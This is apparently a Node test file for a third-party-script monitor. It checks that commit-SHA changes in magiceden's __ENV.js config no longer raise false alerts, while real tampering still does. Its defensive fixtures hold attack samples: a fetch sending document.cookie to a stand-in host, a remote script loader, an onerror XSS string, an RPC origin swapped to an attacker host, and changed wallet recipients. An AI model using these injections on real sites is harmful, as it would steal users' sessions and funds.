// magiceden.io false alarm (2026-12-29 08:27 Tehran, 04:57 UTC): https://magiceden.us/__ENV.js (next-runtime-env,
// 215 B, pure JSON data) fired "Third-party script content changed (same URL)" 96f8b914... -> d0d2bdd5... because
// NEXT_PUBLIC_COMMIT_SHA changes on every magiceden deploy (cd18593c... -> cfeb8618...). The fixtures are the real
// bodies: the three cd18 key orders from 2026-12-26 and the cfeb bodies served on 2026-12-29 (one is the exact head
// stored as KV evidence ev:magiceden.io:1798507227569). Their old canonical hashes reproduce the alert's 96f8b914 and
// d0d2bdd5. Also covers: a pure-data config that turns into code still alerts, values that can redirect or rob
// users (URL origins, wallet addresses, markup) still alert, and a script host that comes back within 7 days does
// not re-alert as a new host. No test sends a real Telegram message (fetch is stubbed).
import test from "node:test";
import assert from "node:assert/strict";
import { readFileSync, readdirSync } from "node:fs";
import { createHash } from "node:crypto";
import { join } from "node:path";
import { loadWorker, memKV, fakeNet, ROOT } from "./load.mjs";

const FX = join(ROOT, "test", "fixtures");
const read = f => readFileSync(join(FX, f), "utf8");
const OLD = ["magiceden-env-bc9c4c49a7d2.js", "magiceden-env-1f3df5356eca.js", "magiceden-env-3ff0d3b446e3.js"].map(read); // commit cd18593c
const NEW = readdirSync(FX).filter(f => f.startsWith("magiceden-env-cfeb-")).sort().map(read); // commit cfeb8618 (2026-12-29)
const sha = s => createHash("sha256").update(s).digest("hex");
// the canonical form the previous monitor (b3bbf76a) stored: window.X=<JSON with keys sorted>;
function canonV1(t) { const m = t.match(/^\s*window\.([A-Za-z_$][\w$]*)\s*=\s*(\{[\s\S]*\})\s*;?\s*$/); const cj = v => Array.isArray(v) ? "[" + v.map(cj).join(",") + "]" : v && typeof v === "object" ? "{" + Object.keys(v).sort().map(k => JSON.stringify(k) + ":" + cj(v[k])).join(",") + "}" : JSON.stringify(v); return sha("window." + m[1] + "=" + cj(JSON.parse(m[2])) + ";"); }
const ENV = (KV) => ({ KV, TG_TOKEN: "test-token", WEBHOOK_SECRET: "test-secret", ADMIN_CHAT_ID: "1" });
const T0 = Date.UTC(2026, 11, 29, 4, 57), RUN = 5 * 60 * 1000, DAY = 86400000;
const D = "magiceden.io", SRC = "https://magiceden.us/__ENV.js";
const FAST = { "https://data.iana.org/rdap/dns.json": { body: JSON.stringify({ services: [] }), headers: { "content-type": "application/json" } }, [`https://www.whois.com/whois/${D}`]: { status: 404, body: "" } };
const homeWith = srcs => `<html><head>${srcs.map(s => `<script src="${s}"></script>`).join("")}</head><body>ok</body></html>`;

function tgLog() { const sent = []; return { sent, telegram: async (url, init) => { sent.push(JSON.parse(init.body)); return new Response(JSON.stringify({ ok: true, result: {} }), { headers: { "content-type": "application/json" } }); } }; }
const seed = (snapExtra = {}) => memKV({ doms: [D], [`dom:${D}`]: { chats: [1], snap: { d: D, site: D, zone: D, at: 1, ok: { ns: true, web: true }, ns: ["ada.ns.cloudflare.com"], tpHosts: ["magiceden.us"], tp: {}, drainer: [], ...snapExtra } } });
// one cron run; scripts: { url: body }
async function run(W, KV, t, scripts, when) {
  const pages = { [`https://${D}/`]: homeWith(Object.keys(scripts)), ...FAST };
  for (const [u, b] of Object.entries(scripts)) pages[u] = { body: b, headers: { "content-type": "application/javascript" } };
  globalThis.fetch = fakeNet({ ns: { [D]: ["ada.ns.cloudflare.com."] }, pages, telegram: t.telegram });
  // snapshot() stamps n.at with Date.now(): pin the clock to this run's time so day-based history is testable
  const now0 = Date.now; Date.now = () => when; let r;
  try { r = await W.__t.cron(ENV(KV), when); } finally { Date.now = now0; }
  assert.ok(r.subreq < 50, `subrequests ${r.subreq}`);
  return r;
}
const snapOf = KV => JSON.parse(KV.m.get(`dom:${D}`)).snap;

test("fixtures: real __ENV.js bodies reproduce the live alert 96f8b914 -> d0d2bdd5 and differ only in the commit SHA value", () => {
  assert.ok(NEW.length >= 2);
  for (const v of OLD) assert.equal(canonV1(v).slice(0, 8), "96f8b914");
  for (const v of NEW) { assert.equal(canonV1(v).slice(0, 8), "d0d2bdd5"); assert.equal(v.length, 215); }
  const obj = v => JSON.parse(v.slice(v.indexOf("=") + 1).trim().replace(/;$/, ""));
  const a = obj(OLD[0]), b = obj(NEW[0]);
  assert.deepEqual(Object.keys(a).sort(), Object.keys(b).sort());
  assert.notEqual(a.NEXT_PUBLIC_COMMIT_SHA, b.NEXT_PUBLIC_COMMIT_SHA);
  assert.deepEqual({ ...a, NEXT_PUBLIC_COMMIT_SHA: 0 }, { ...b, NEXT_PUBLIC_COMMIT_SHA: 0 });
});

test("regression 2026-12-29: magiceden deploys (commit SHA cd18 -> cfeb -> more) never fire tpHash, in any key order", async () => {
  const W = await loadWorker("frontwarden-monitor"); const t = tgLog();
  const KV = seed({ tp: { [SRC]: canonV1(OLD[0]) }, tpSeen: { [SRC]: [canonV1(OLD[0])] } }); // as the live monitor stored it
  const deploy = (v, c) => v.replace(/"NEXT_PUBLIC_COMMIT_SHA":"[0-9a-f]{40}"/, `"NEXT_PUBLIC_COMMIT_SHA":"${c}"`);
  const seq = [OLD[1], OLD[2], ...NEW, NEW[0], ...[1, 2, 3, 4, 5, 6, 7].map(i => deploy(NEW[i % NEW.length], sha("deploy" + i).slice(0, 40)))];
  for (const [i, body] of seq.entries()) assert.deepEqual((await run(W, KV, t, { [SRC]: body }, T0 + i * RUN)).alerts, [], `run ${i}`);
  assert.equal(t.sent.length, 0, "no Telegram message");
  assert.equal([...KV.m.keys()].filter(k => k.startsWith("ev:")).length, 0, "no evidence for a non-change");
  assert.equal(snapOf(KV).tpCanon, 2);
});

test("ordinary value changes in a pure-data config (flags, fees, numbers, booleans) do not alert", async () => {
  const W = await loadWorker("frontwarden-monitor"); const t = tgLog(); const KV = seed();
  const cfg = o => "window.__ENV = " + JSON.stringify(o) + ";";
  const base = { NEXT_PUBLIC_COMMIT_SHA: "a".repeat(40), FEE_BP: "150", MAX: 20, ON: true, LIST: ["x", "y"], NESTED: { v: "1.2.3", n: null } };
  const seq = [base, { ...base, FEE_BP: "9999" }, { ...base, MAX: 21, ON: false }, { ...base, LIST: ["z", "w"], NESTED: { v: "1.2.4", n: null } }];
  for (const [i, o] of seq.entries()) assert.deepEqual((await run(W, KV, t, { [SRC]: cfg(o) }, T0 + i * RUN)).alerts, [], `run ${i}`);
  assert.equal(t.sent.length, 0);
});

test("pure-data config still alerts on what matters: new key, type change, URL origin, wallet address, markup", async () => {
  const W = await loadWorker("frontwarden-monitor"); const t = tgLog();
  const cfg = o => "window.__ENV = " + JSON.stringify(o) + ";";
  const base = { SHA: "b".repeat(40), RPC: "https://rpc.magiceden.io/v1/abc", FEE_TO: "0x" + "1".repeat(40), SOL_FEE_TO: "TokenkegQfeZyiNwAJbNbGKPFXCWuBvf9Ss623VxNkcB", NOTE: "hello" };
  const cases = [
    ["key added", { ...base, EXTRA: "1" }],
    ["value type changed", { ...base, NOTE: { x: 1 } }],
    ["RPC origin changed", { ...base, RPC: "https://rpc.attacker.example/v1/abc" }],
    ["EVM fee recipient changed", { ...base, FEE_TO: "0x" + "2".repeat(40) }],
    ["Solana fee recipient changed", { ...base, SOL_FEE_TO: "9xQeWvG816bUx9EPjHmaT23yvVM2ZWbrrpZb9PusVFin" }],
    ["markup in a value", { ...base, NOTE: "<img src=x onerror=alert(1)>" }],
  ];
  for (const [i, [name, o]] of cases.entries()) {
    const KV = seed();
    assert.deepEqual((await run(W, KV, t, { [SRC]: cfg(base) }, T0)).alerts, [], `${name}: baseline run`);
    // same-origin RPC path change and a new SHA are ordinary
    assert.deepEqual((await run(W, KV, t, { [SRC]: cfg({ ...base, SHA: "c".repeat(40), RPC: "https://rpc.magiceden.io/v2/def" }) }, T0 + RUN)).alerts, [], `${name}: ordinary change`);
    assert.deepEqual((await run(W, KV, t, { [SRC]: cfg(o) }, T0 + 2 * RUN)).alerts, ["tpHash"], name);
  }
});

test("a pure-data config that turns into code always alerts (the real attack case), with KV evidence", async () => {
  const W = await loadWorker("frontwarden-monitor"); const t = tgLog();
  const codes = [
    NEW[0] + "fetch('https://x.example/'+document.cookie);",
    NEW[0].replace(/\{.*\}/, "(function(){var s=document.createElement('script');s.src='https://x.example/d.js';document.head.appendChild(s);return {}})()"),
    "window.__ENV = " + JSON.stringify({ a: 1 }) + "; window.onload = {\"a\":1};",
    "window.__ENV = {\"a\":1} // comment\n",
    "window.__ENV = {a:1};",
    "self.__ENV = JSON.parse(atob('e30='));",
  ];
  for (const [i, code] of codes.entries()) {
    const KV = seed();
    assert.deepEqual((await run(W, KV, t, { [SRC]: NEW[0] }, T0)).alerts, [], `case ${i} baseline`);
    assert.deepEqual((await run(W, KV, t, { [SRC]: NEW[1] }, T0 + RUN)).alerts, [], `case ${i} same data`);
    assert.deepEqual((await run(W, KV, t, { [SRC]: code }, T0 + 2 * RUN)).alerts, ["tpHash"], `case ${i}: ${code.slice(0, 60)}`);
    assert.equal([...KV.m.keys()].filter(k => k.startsWith(`ev:${D}:`)).length, 1, `case ${i} evidence`);
  }
});

test("several self/window/globalThis data assignments in one file and large (< 64 KB) configs are shape-hashed too", async () => {
  const W = await loadWorker("frontwarden-monitor"); const t = tgLog(); const KV = seed();
  const f = (sha_, big) => `self.__ENV = ${JSON.stringify({ SHA: sha_ })};\nwindow.__BUILD = ${JSON.stringify([{ id: sha_, pages: ["/a", "/b"] }])}\nglobalThis.__BIG = ${JSON.stringify({ blob: big })};`;
  assert.deepEqual((await run(W, KV, t, { [SRC]: f("1".repeat(40), "q".repeat(30000)) }, T0)).alerts, []);
  assert.deepEqual((await run(W, KV, t, { [SRC]: f("2".repeat(40), "r".repeat(30000)) }, T0 + RUN)).alerts, []);
  // at or over 64 KB the file is hashed byte for byte again
  const KV2 = seed(); const huge = c => "window.__ENV = " + JSON.stringify({ a: c.repeat(70000) }) + ";";
  assert.deepEqual((await run(W, KV2, t, { [SRC]: huge("x") }, T0)).alerts, []);
  assert.deepEqual((await run(W, KV2, t, { [SRC]: huge("y") }, T0 + RUN)).alerts, ["tpHash"]);
});

test("upgrade from the previous monitor: one silent re-baseline for pure data only, then code still alerts", async () => {
  const W = await loadWorker("frontwarden-monitor"); const t = tgLog();
  // the live magiceden.io snapshot after the 2026-12-29 alert: v1 canonical hashes, no tpCanon
  const KV = seed({ tp: { [SRC]: canonV1(NEW[0]) }, tpSeen: { [SRC]: [canonV1(OLD[0]), canonV1(NEW[0])] }, tpSize: { [SRC]: 215 } });
  assert.deepEqual((await run(W, KV, t, { [SRC]: NEW[1] }, T0)).alerts, []);
  assert.equal(snapOf(KV).tpCanon, 2);
  assert.deepEqual((await run(W, KV, t, { [SRC]: NEW[0] + ";fetch('/x')" }, T0 + RUN)).alerts, ["tpHash"]);
  // a code script on an old snapshot is never re-baselined
  const A = "!function(){window.v=1}();", B = "!function(){window.v=2}();";
  const KV2 = seed({ tp: { [SRC]: sha(A) }, tpSeen: { [SRC]: [sha(A)] } });
  assert.deepEqual((await run(W, KV2, t, { [SRC]: B }, T0)).alerts, ["tpHash"]);
});

test("a web fetch failure keeps the stored tpCanon and host history (no alert on the next good run)", async () => {
  const W = await loadWorker("frontwarden-monitor"); const t = tgLog(); const KV = seed();
  assert.deepEqual((await run(W, KV, t, { [SRC]: NEW[0] }, T0)).alerts, []);
  globalThis.fetch = fakeNet({ ns: { [D]: ["ada.ns.cloudflare.com."] }, pages: { ...FAST }, telegram: t.telegram }); // homepage unreachable
  { const now0 = Date.now; Date.now = () => T0 + RUN; try { assert.deepEqual((await W.__t.cron(ENV(KV), T0 + RUN)).alerts, []); } finally { Date.now = now0; } }
  const s = snapOf(KV); assert.equal(s.tpCanon, 2); assert.ok(s.tpHostSeen && s.tpHostSeen["magiceden.us"] != null);
  assert.deepEqual((await run(W, KV, t, { [SRC]: NEW[1] }, T0 + 2 * RUN)).alerts, []);
});

test("tpHost: a script host that left and came back within 7 days does not re-alert; a never-seen host and a host gone > 7 days do", async () => {
  const W = await loadWorker("frontwarden-monitor"); const t = tgLog(); const KV = seed();
  const A = "https://magiceden.us/__ENV.js", B = "https://consent.vendor.example/banner.js", C = "https://new.vendor.example/x.js";
  const code = "!function(){window.v=1}();";
  let at = T0;
  assert.deepEqual((await run(W, KV, t, { [A]: NEW[0], [B]: code }, at)).alerts, ["tpHost"], "B is new");
  assert.deepEqual((await run(W, KV, t, { [A]: NEW[0] }, at += RUN)).alerts, [], "B gone");
  assert.deepEqual((await run(W, KV, t, { [A]: NEW[0], [B]: code }, at += 3 * DAY)).alerts, [], "B back after 3 days: seen before");
  assert.deepEqual((await run(W, KV, t, { [A]: NEW[0] }, at += RUN)).alerts, []);
  assert.deepEqual((await run(W, KV, t, { [A]: NEW[0], [C]: code }, at += RUN)).alerts, ["tpHost"], "C never seen");
  assert.deepEqual((await run(W, KV, t, { [A]: NEW[0] }, at += RUN)).alerts, []);
  assert.deepEqual((await run(W, KV, t, { [A]: NEW[0], [B]: code }, at += 8 * DAY)).alerts, ["tpHost"], "B gone 8+ days: new again");
  assert.ok(!("new.vendor.example" in snapOf(KV).tpHostSeen), "C aged out after 7 days");
});

test("sibling TLD magiceden.us stays third-party for magiceden.io (a takeover of it must still alert)", async () => {
  const W = await loadWorker("frontwarden-monitor"); const t = tgLog(); const KV = seed();
  await run(W, KV, t, { [SRC]: NEW[0] }, T0);
  const s = snapOf(KV); assert.ok(SRC in s.tp); assert.deepEqual(s.tpHosts, ["magiceden.us"]);
  assert.deepEqual((await run(W, KV, t, { [SRC]: "!function(){/* taken over */window.x=1}();" }, T0 + RUN)).alerts, ["tpHash"]);
});
